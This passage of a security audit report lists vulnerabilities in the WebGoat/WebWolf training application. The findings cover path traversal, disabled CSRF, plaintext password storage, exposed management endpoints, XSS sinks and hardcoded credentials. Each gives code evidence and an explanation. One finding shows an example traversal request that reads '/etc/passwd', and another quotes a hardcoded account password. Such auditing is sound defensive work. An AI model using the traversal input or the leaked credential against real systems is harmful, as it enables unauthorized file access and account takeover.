    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the absolute server-side upload directory path to any caller (no authentication check). This leaks internal filesystem layout, aiding further attacks such as path traversal or targeted file access.

### [LOW] Username used unsanitized in file path and generated link
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationDir = new File(fileLocation, username);
```
- **Explanation**: The authenticated username is concatenated into the destination path without validation. If a username contains path separators or `..` segments, the upload directory can escape the intended base directory, compounding the traversal risk above.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path traversal / arbitrary file read via `/files/**` resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The handler maps the `/files/**` URL pattern directly onto a filesystem location with no normalization or allow-list of the captured path. A request such as `/files/../../etc/passwd` (or encoded variants) is resolved against the configured `fileLocation`, letting an attacker read arbitrary files readable by the application process outside the intended directory. This is a classic directory traversal / arbitrary file read.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection removes the anti-forgery token check for all state-changing requests. An attacker can craft cross-site requests (e.g., forms or fetches) that trigger authenticated actions such as file uploads, file deletion, or request creation on behalf of a logged-in user, since the session cookie is sent automatically.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The application uses a no-op password encoder, meaning passwords are stored and compared in plaintext. Anyone with access to the user store (or who can read the credential data) can recover all user passwords, and authentication provides no protection against credential disclosure.

### [MEDIUM] Unauthenticated POST access to sensitive endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: POST requests to `/files` and `/requests` are permitted without authentication. An unauthenticated attacker can invoke these endpoints directly (e.g., uploading files or creating requests), bypassing the intended authenticated-only access control for these operations.

### [LOW] Unauthenticated GET access to file-related endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-43`
- **CWE**: CWE-284
- **Evidence**:
```
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
```
- **Explanation**: GET requests to `/files/**` and `/fileupload/**` are permitted without authentication, exposing file-related resources to anonymous users. If these endpoints serve user-uploaded or sensitive files, unauthenticated users can read them.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Management endpoints exposed with sensitive details (env, configprops, health)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints expose the full environment and all configuration properties (including any secrets injected via environment variables, e.g. `WEBGOAT_KEYSTORE_PASSWORD`, `WEBGOAT_OAUTH_CLIENTSECRET`), and `health` shows details always. If these endpoints are reachable (e.g., on the same port/context without authentication), an unauthenticated attacker can enumerate secrets and internal configuration.

### [MEDIUM] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Every error response includes full stack traces, leaking internal class names, file paths, and framework internals that aid attackers in crafting further exploits.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: If the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set, the keystore is protected by the well-known default password `password`, allowing anyone who obtains the keystore file (or the classpath resource `goatkeystore.pkcs12`) to decrypt/extract the private key and impersonate the server.

### [LOW] Default OAuth client credentials in source
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The defaults are `dummy`, so they are not real secrets, but the file ships a default OAuth registration that silently falls back to placeholder credentials rather than failing fast; if deployed without the env vars, the app runs with a non-functional/misconfigured OAuth client instead of refusing to start.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credential in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `Jerry` account is embedded in shipped client-side code and is readable by anyone who can fetch the file. An attacker can reuse it to authenticate against `JWT/refresh/login` and obtain access/refresh tokens, bypassing the intended credential flow.

### [MEDIUM] Authentication tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-522
- **Evidence**:
```
            localStorage.setItem('access_token', response['access_token']);
            localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is readable by any script running on the page. Any XSS or injected script can exfiltrate both tokens and reuse them to access protected endpoints until expiry, including the refresh token for obtaining new access tokens.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] XSS via unsanitized server response rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
```
- **Explanation**: `feedback` is attacker-influenced server response data (the attack endpoint's response). It is passed through `removeSlashesFromJSON` (which only strips backslashes) and `polyglot.t()`, then injected via `.html()`. Any HTML/JavaScript in the response is executed in the page context, allowing script injection (e.g., stealing session/tokens or performing actions as the user). The same pattern exists in `renderOutput` (line 180) and in `render` (line 47, `this.$el.find('.lesson-content').html(this.model.get('content'))`), where model content is injected as raw HTML.

### [HIGH] XSS via unsanitized server response rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: `output` comes from the server response to the attack form submission and is rendered as raw HTML. An attacker who can influence the response (e.g., via a crafted attack payload) can inject arbitrary markup/script into the page, executing in the application's origin.

### [MEDIUM] XSS via raw HTML injection of model content
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The lesson `content` is injected as raw HTML without sanitization. If the content is derived from server-side or user-influenced data, it permits arbitrary HTML/script injection. (Note: this is a deliberately vulnerable training app, but the sink is unsanitized by design.)
